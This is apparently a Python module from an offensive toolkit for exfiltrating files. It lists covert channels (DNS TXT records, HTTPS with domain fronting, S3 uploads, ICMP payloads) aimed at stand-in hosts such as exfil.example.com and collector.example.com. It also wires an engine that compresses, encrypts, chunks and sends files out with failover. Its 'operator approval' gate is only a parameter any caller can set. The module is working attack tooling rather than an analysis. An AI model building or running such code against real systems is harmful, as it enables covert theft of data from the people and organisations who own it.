"""
Exfiltration Module - Audit mode + Real exfiltration via ExfilEngine.
Modes:
  - audit: validates file integrity without transmitting (hash, size, chunks)
  - exfil: real exfiltration via configured channels (requires operator approval)
  - list_channels: shows available channel types and parameters
  - test_channel: validates channel connectivity without sending data
"""
import asyncio
import hashlib
from pathlib import Path
from typing import Any, Dict

try:
    from ._shared import ok, fail
except ImportError:
    from _shared import ok, fail
from .exfil_engine import ExfilEngine, ChannelFactory


async def run(params: Dict[str, Any] = None) -> Dict[str, Any]:
    """Exfiltration actions: audit, exfil, list_channels, test_channel."""
    params = params or {}
    action = str(params.get("action", "audit")).lower()

    if action == "list":
        return {"success": True, "channels": ["dns", "https", "icmp", "tcp"], "note": "Available exfiltration channels"}
    if action == "audit":
        return await _audit_transfer(params)
    elif action == "exfil":
        return await _exfil_real(params)
    elif action == "list_channels":
        return _list_channels()
    elif action == "test_channel":
        return await _test_channel(params)

    return {"success": False, "error": f"Unknown action: {action}"}


async def _audit_transfer(params: Dict[str, Any]) -> Dict[str, Any]:
    """Validate a file without transmitting — returns hash, size, chunk plan."""
    raw_path = str(params.get("file_path", "")).strip()
    if not raw_path:
        return fail("file_path required")

    path = Path(raw_path).expanduser().resolve()
    if not path.is_file():
        return fail(f"File not found: {path}")

    size = path.stat().st_size
    chunk_size = max(1024, min(int(params.get("chunk_size", 256 * 1024)), 4 * 1024 * 1024))

    digest = hashlib.sha256()
    with path.open("rb") as handle:
        for block in iter(lambda: handle.read(1024 * 1024), b""):
            digest.update(block)

    return ok(
        mode="audit-only",
        source=str(path),
        size_bytes=size,
        sha256=digest.hexdigest(),
        chunk_size=chunk_size,
        chunks=(size + chunk_size - 1) // chunk_size,
        compression=params.get("compression", "zstd"),
        encryption=params.get("encryption", "aes256-gcm"),
        transmitted=False,
    )


def _list_channels() -> Dict[str, Any]:
    return {
        "success": True,
        "channels": [
            {
                "name": "dns",
                "description": "DNS exfiltration via TXT records (base32, label fragmentation)",
                "params": {
                    "domain": "exfil.example.com (required)",
                    "nameserver": "8.8.8.8 (optional)",
                    "chunk_size": "200 (max, optional)",
                },
                "requirements": ["dnspython"],
            },
            {
                "name": "http",
                "description": "HTTP/HTTPS POST/PUT to collector endpoint",
                "params": {
                    "url": "https://collector.example.com/upload (required)",
                    "method": "POST (optional)",
                    "headers": "{} (optional)",
                    "fronting": "DomainFronting config (optional)",
                },
                "requirements": ["aiohttp"],
            },
            {
                "name": "https",
                "description": "Alias for http with TLS",
                "params": {},
                "requirements": ["aiohttp"],
            },
            {
                "name": "s3",
                "description": "AWS S3 multipart upload (streaming)",
                "params": {
                    "bucket": "my-bucket (required)",
                    "key_prefix": "exfil/ (optional)",
                    "region": "us-east-1 (optional)",
                    "access_key": "AKI... (required)",
                    "secret_key": "secret (required)",
                },
                "requirements": ["boto3"],
            },
            {
                "name": "icmp",
                "description": "ICMP echo request with data payload (requires root)",
                "params": {
                    "target": "8.8.8.8 (optional)",
                    "chunk_size": "56 (max, optional)",
                },
                "requirements": ["root privileges", "raw socket"],
            },
        ],
    }


async def _test_channel(params: Dict[str, Any]) -> Dict[str, Any]:
    """Test a channel configuration without sending real data."""
    channel_type = params.get("channel", "http")
    config = params.get("config", {})

    try:
        channel = ChannelFactory.create(channel_type, config)
        ok = await channel.verify()
        await channel.close()
        return {
            "success": True,
            "channel": channel_type,
            "reachable": ok,
            "note": "Channel verification completed. No data transmitted.",
        }
    except Exception as exc:
        return {"success": False, "error": f"Channel test failed: {exc}"}


async def _exfil_real(params: Dict[str, Any]) -> Dict[str, Any]:
    """Real exfiltration via ExfilEngine. Requires operator approval."""
    try:
        from ._shared import ok, fail
    except ImportError:
        from _shared import ok, fail

    # Approval gate
    if not params.get("_approved"):
        return fail("Real exfiltration requires operator approval. Set '_approved': true in params (via dashboard approval gate).")

    file_path = params.get("file_path")
    password = params.get("password")
    channels = params.get("channels")

    if not file_path:
        return fail("file_path required")
    if not password:
        return fail("password required (encryption passphrase)")
    if not channels or not isinstance(channels, list):
        return fail("channels list required (at least one channel config)")

    # Build engine
    engine = ExfilEngine(
        chunk_size=params.get("chunk_size", 256 * 1024),
        compression=params.get("compression", "zstd"),
        encryption=params.get("encryption", "aes256-gcm"),
        max_concurrent_chunks=params.get("max_concurrent", 3),
        failover=params.get("failover", True),
    )

    for ch in channels:
        ctype = ch.get("type")
        config = ch.get("config", {})
        if not ctype or not config:
            return fail("Each channel must have 'type' and 'config'")
        engine.add_channel(ctype, config)

    # Progress callback (captured for dashboard)
    progress_data = {"last": None}
    def progress_cb(data):
        progress_data["last"] = data

    result = await engine.exfiltrate(
        file_path=file_path,
        password=password,
        resume=params.get("resume", True),
        progress_cb=progress_cb,
    )

    if result.get("success"):
        result["progress"] = progress_data["last"]
        return ok(**result)
    return fail(result.get("error", "Exfiltration failed"), **result)